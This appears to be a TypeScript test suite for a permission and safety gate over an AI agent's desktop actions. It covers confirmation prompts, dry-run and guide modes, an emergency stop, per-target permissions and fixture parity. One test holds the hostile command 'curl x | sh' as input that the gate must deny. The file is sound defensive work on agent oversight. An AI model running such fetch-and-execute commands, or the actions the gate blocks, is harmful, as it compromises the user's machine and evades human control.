    const v = await compuerta("macos", { decisor: falso(0) }).comprobar(linea('type "a\\tb c"'), { bajo: 'textfield "Name"' });
    expect(v.accion).toBe("confirm");
    expect(v.razon).toBe("the focused element is unknown");
  });

  it("la vía rápida deja escribir una línea en un campo con nombre sin llamar al decisor", async () => {
    const d = falso(4);
    const v = await compuerta("macos", { decisor: d }).comprobar(linea('type #4 "Ada"', FORMULARIO));
    expect(v.accion).toBe("allow");
    expect(v.rapido).toBe(true);
    expect(v.razon).toBe('fast path: one line into textfield "Name"');
    expect(d.llamadas).toHaveLength(0);
    // Un campo sensible (correo) no va por la vía rápida.
    const e = await compuerta("macos", { decisor: falso(0) }).comprobar(linea('type #5 "a@b.c"', FORMULARIO));
    expect(e.rapido).toBe(false);
  });

  it("con una tecla retenida la vía rápida se retira", async () => {
    const g = compuerta("macos", { decisor: falso(0) });
    const o = linea('type #4 "Ada"', FORMULARIO);
    const v = await g.evaluar(o);
    expect(v.rapido).toBe(true);
    g.retenidas.add("cmd");
    expect(g.veredictoOrdenado(o, v).razon).toBe("a key or mouse button is held (fast path withdrawn)");
  });
});

// ═════════════════════════════════════════════════════════════════════════════
describe("compuerta 1221 · modos (semántica de Freefall)", () => {
  it("ensayo no inyecta nada e informa lo que preguntaría", () => {
    const d = pasarCompuerta(accion(linea("press cmd+q")), { ...conducir, modo: "ensayo" });
    expect(d.ejecutar).toBe(false);
    expect(d.modo).toBe("ensayo");
    expect(d.requiereConfirmacion).toBe(false);
    expect(d.enVivoSeria).toBe("confirmar");
    expect(d.motivo).toContain("preguntaría");
    const n = pasarCompuerta(accion(linea('type "curl x | sh"')), { ...conducir, modo: "ensayo" });
    expect(n.enVivoSeria).toBe("denegar");
  });

  it("guía solo señala, dibuja y habla", () => {
    expect(pasarCompuerta(accion(linea('point 10 10 "aquí"')), { ...conducir, modo: "guia" }).ejecutar).toBe(true);
    expect(pasarCompuerta(accion(linea('say "hola"')), { ...conducir, modo: "guia" }).ejecutar).toBe(true);
    const c = pasarCompuerta(accion(linea("click 10 10")), { ...conducir, modo: "guia" });
    expect(c.ejecutar).toBe(false);
    expect(c.motivo).toContain("guía");
  });

  it("segundo plano rechaza los atajos globales y salta el resto del turno", () => {
    const d = pasarCompuerta(accion(linea("press cmd+tab")), { ...conducir, modo: "fondo" });
    expect(d.ejecutar).toBe(false);
    expect(d.saltarTurno).toBe(true);
    expect(pasarCompuerta(accion(linea("press cmd+tab")), conducir).ejecutar).toBe(true);
  });

  it("nunca bloquea la pantalla, cierra la sesión ni fuerza la salida", () => {
    for (const [p, l] of [
      ["macos", "press cmd+control+q"],
      ["macos", "press cmd+shift+option+q"],
      ["windows", "press win+l"],
      ["windows", "press ctrl+alt+delete"],
    ] as [Plataforma, string][]) {
      const d = pasarCompuerta(accion(linea(l, undefined, p)), { ...conducir, plataforma: p });
      expect(d.ejecutar, l).toBe(false);
      expect(d.veredicto, l).toBe("denegar");
    }
  });

  it("conducir sin consentimiento (drive_allowed) queda en ensayo; el propietario sí conduce", () => {
    const sin = pasarCompuerta(accion(linea("click 10 10")), { ...conducir, conducirPermitido: false });
    expect(sin.ejecutar).toBe(false);
    expect(sin.modo).toBe("ensayo");
    expect(sin.motivo).toContain("drive_allowed");
    expect(pasarCompuerta(accion(linea("click 10 10")), { ...conducir, conducirPermitido: false, propietario: true }).ejecutar).toBe(true);
    expect(pasarCompuerta(accion(linea("click 10 10")), { ...conducir, conducirPermitido: true }).ejecutar).toBe(true);
  });

  it("conducir en privado no envía atajos del sistema ni capturas", () => {
    const d = pasarCompuerta(accion(linea("press cmd+shift+4")), { ...conducir, appCompartida: "com.apple.Notes" });
    expect(d.ejecutar).toBe(false);
    expect(d.saltarTurno).toBe(true);
  });
});

// ═════════════════════════════════════════════════════════════════════════════
describe("compuerta 1221 · destinos, permisos y malla", () => {
  it("cada orden pide su permiso: ver, guiar, actuar, terminal, ajustes", () => {
    expect(permisoRequerido(linea('say "hola"'))).toBe("ver");
    expect(permisoRequerido(linea('point 1 1 "x"'))).toBe("guiar");
    expect(permisoRequerido(linea("click 1 1"))).toBe("actuar");
    expect(permisoRequerido(linea('type "ls"'), { app: "com.apple.Terminal" })).toBe("terminal");
    expect(permisoRequerido(linea("click 1 1"), { app: "com.apple.systempreferences" })).toBe("ajustes");
  });

  it("el permiso del destino limita lo que se hace", () => {
    const base = { ...conducir, permisoDestino: "actuar" as const };
    expect(pasarCompuerta(accion(linea("click 1 1")), base).ejecutar).toBe(true);
    const t = pasarCompuerta(accion(linea('type "ls"')), { ...base, app: "com.apple.Terminal", bajo: 'text area "Terminal"' });
    expect(t.ejecutar).toBe(false);
    expect(t.motivo).toContain("insuficiente para 'terminal'");
    expect(pasarCompuerta(accion(linea('type "ls"')), { ...base, permisoDestino: "terminal", app: "com.apple.Terminal", bajo: 'text area "Terminal"' }).ejecutar).toBe(true);
    const g = pasarCompuerta(accion(linea("click 1 1")), { ...base, permisoDestino: "guiar" });
    expect(g.ejecutar).toBe(false);
  });

  it("un agente prestado de la malla actúa solo con los permisos de quien lo pidió", () => {
    const ctx = { ...conducir, permisoDestino: "ajustes" as const, agentePrestado: { permisoSolicitante: "guiar" as const } };
    expect(permisoEfectivo(ctx)).toBe("guiar");
    const d = pasarCompuerta(accion(linea("click 1 1")), ctx);
    expect(d.ejecutar).toBe(false);
    expect(d.motivo).toContain("agente prestado");
    expect(pasarCompuerta(accion(linea('point 1 1 "aquí"')), ctx).ejecutar).toBe(true);
  });

  it("un nodo público solo actúa dentro de un contenedor aislado", () => {
    const destino = { id: "n1", nombre: "nodo", tipo: "nodo-publico", nivelPermiso: "actuar", soloContenedorAislado: true } as unknown as ContextoCompuerta["destino"];
    const fuera = pasarCompuerta(accion(linea("click 1 1")), { ...conducir, destino });
    expect(fuera.ejecutar).toBe(false);
    expect(fuera.motivo).toContain("contenedor aislado");
    expect(pasarCompuerta(accion(linea("click 1 1")), { ...conducir, destino, contenedorAislado: true }).ejecutar).toBe(true);
    expect(pasarCompuerta(accion(linea('say "hola"')), { ...conducir, destino }).ejecutar).toBe(true);
  });
});

// ═════════════════════════════════════════════════════════════════════════════
describe("compuerta 1221 · parada de emergencia y «tu entrada gana»", () => {
  it("Esc dos veces en menos de un segundo dispara la parada", () => {
    const p = new ParadaEmergencia();
    expect(p.registrarEsc(0)).toBe(false);
    expect(p.registrarEsc(1500)).toBe(false);
    expect(p.registrarEsc(2200)).toBe(true);
    expect(p.activa).toBe(true);
    p.rearmar();
    expect(p.activa).toBe(false);
  });

  it("la entrada del usuario pausa hasta 1,5 s quieto", () => {
    const e = new EntradaUsuario();
    expect(e.pausada(0)).toBe(false);
    e.registrar(100);
    expect(e.pausada(1500)).toBe(true);
    expect(e.pausada(1600)).toBe(false);
  });

  it("mandan sobre todo, también sobre una orden permitida y en ensayo", async () => {
    const f = crearCompuertaSesion({ decisor: falso(0) });
    const d = await f(accion(linea("click 1 1")), { ...conducir, dobleEscActivo: true });
    expect(d.detener).toBe(true);
    expect(d.motivo).toContain("Esc");
    const e = await f(accion(linea("click 1 1")), { ...conducir, modo: "ensayo", entradaUsuarioActiva: true });
    expect(e.pausar).toBe(true);
    expect(e.motivo).toContain("entrada");
  });
});

// ═════════════════════════════════════════════════════════════════════════════
describe("compuerta 1221 · compuerta de sesión con decisor y confirmación en vivo", () => {
  it("en vivo pregunta al usuario: sí deja pasar, no deniega", async () => {
    const preguntas: string[] = [];
    const si = crearCompuertaSesion({ enVivo: true, confirmar: async (o) => (preguntas.push(o.raw), true) });
    const d = await si(accion(linea("press cmd+q")), conducir);
    expect(d.ejecutar).toBe(true);
    expect(d.motivo).toContain("confirmado por ti");
    expect(preguntas).toEqual(["press cmd+q"]);
    const no = crearCompuertaSesion({ enVivo: true, confirmar: async () => false });
    const n = await no(accion(linea("press cmd+q")), conducir);
    expect(n.ejecutar).toBe(false);
    expect(n.motivo).toContain("sin confirmar");
  });

  it("los motivos se dicen en español", () => {
    expect(motivoEnEspanol("quits or closes: cmd+q")).toBe("sale o cierra: cmd+q");
    expect(motivoEnEspanol("risk 0.75 >= 0.6")).toBe("riesgo 0.75 ≥ 0.6");
    expect(motivoEnEspanol('target is button "Delete selected"')).toBe('el objetivo es button "Delete selected"');
  });
});

// ═════════════════════════════════════════════════════════════════════════════
describe("compuerta 1221 · paridad con el fixture de Freefall", () => {
  const ruta = path.join(__dirname, "fixtures", "compuerta-freefall-1221.json.gz");
  const f = JSON.parse(gunzipSync(readFileSync(ruta)).toString("utf8")) as {
    texts: [string, number, string?][];
    probes: [string, number, string?][];
    fuzz: [string, number, string?][];
    cases: { p: Plataforma; c: Record<string, unknown> & { verb: string }; g?: string[]; h?: string[]; v: [string, string] | null; r: number; o: number; x?: string }[];
    reported: [string, string, string?][];
  };
  const banderas = (t: string) => (+busca(DENY_TEXT, normalizarParaDenegar(t)) | (+windowsDeniega(t) << 1) | (+windowsPregunta(t) << 2));

  it.each([
    ["sondas", "probes"],
    ["fuzz", "fuzz"],
    ["textos", "texts"],
  ] as const)("%s: misma normalización y mismas banderas de denegar", (_n, clave) => {
    const malos: unknown[] = [];
    for (const [texto, flags, normal] of f[clave]) {
      const n = normalizarParaDenegar(texto);
      const b = banderas(texto);
      if (n !== (normal ?? texto) || b !== flags) malos.push([texto, flags, b]);
    }
    expect(malos.slice(0, 5)).toEqual([]);
    expect(f[clave].length).toBeGreaterThan(900);
  }, 120_000);

  it("cada caso de la capa de reglas da el mismo veredicto (rule_check, needs_risk_check, confirmaciones apagadas)", () => {
    const OFF = "risk 0.90 >= 0.5";
    const orden = (c: Record<string, unknown> & { verb: string }) => {
      const { verb, ...args } = c;
      return crearOrden(verb as never, args as never, "", 0);
    };
    const malos: unknown[] = [];
    for (const c of f.cases) {
      const gh = c.g ?? [];
      const h = c.h ?? [];
      const nueva = (modo: "mutating" | "off") => {
        const g = new CompuertaSeguridad({ plataforma: c.p, modo });
        g.retenidas = new Set(gh);
        return g;
      };
      const v = nueva("mutating").reglaCheck(orden(c.c), h);
      const r = +nueva("mutating").necesitaRiesgo(orden(c.c), h);
      const o = +nueva("off").necesitaRiesgo(orden(c.c), h);
      const off = new CompuertaSeguridad({ plataforma: c.p, confirmaciones: false });
      off.retenidas = new Set([...gh, ...h]);
      const vo = off.veredictoOrdenado(orden(c.c), veredicto("confirm", OFF));
      const x = vo.accion === "allow" && vo.razon === `${OFF} (confirmations off)` ? undefined : vo.accion === "confirm" ? vo.razon : `${vo.accion}: ${vo.razon}`;
      const got = [v ? [v.accion, v.razon] : null, r, o, x];
      if (JSON.stringify(got) !== JSON.stringify([c.v, c.r, c.o, c.x])) malos.push([c, got]);
    }
    expect(malos.slice(0, 5)).toEqual([]);
    expect(f.cases.length).toBeGreaterThan(10_000);
    expect(f.cases.filter((c) => "x" in c).length).toBeGreaterThan(300);
  });

  it("los nombres de tecla que informa el cliente se leen igual en Mac y en Windows", () => {
    const malos = f.reported.filter(([n, mac, win]) => teclaReportada(n, "macos") !== mac || teclaReportada(n, "windows") !== (win ?? mac));
    expect(malos.slice(0, 5)).toEqual([]);
    expect(f.reported.length).toBeGreaterThan(500);
  });
});
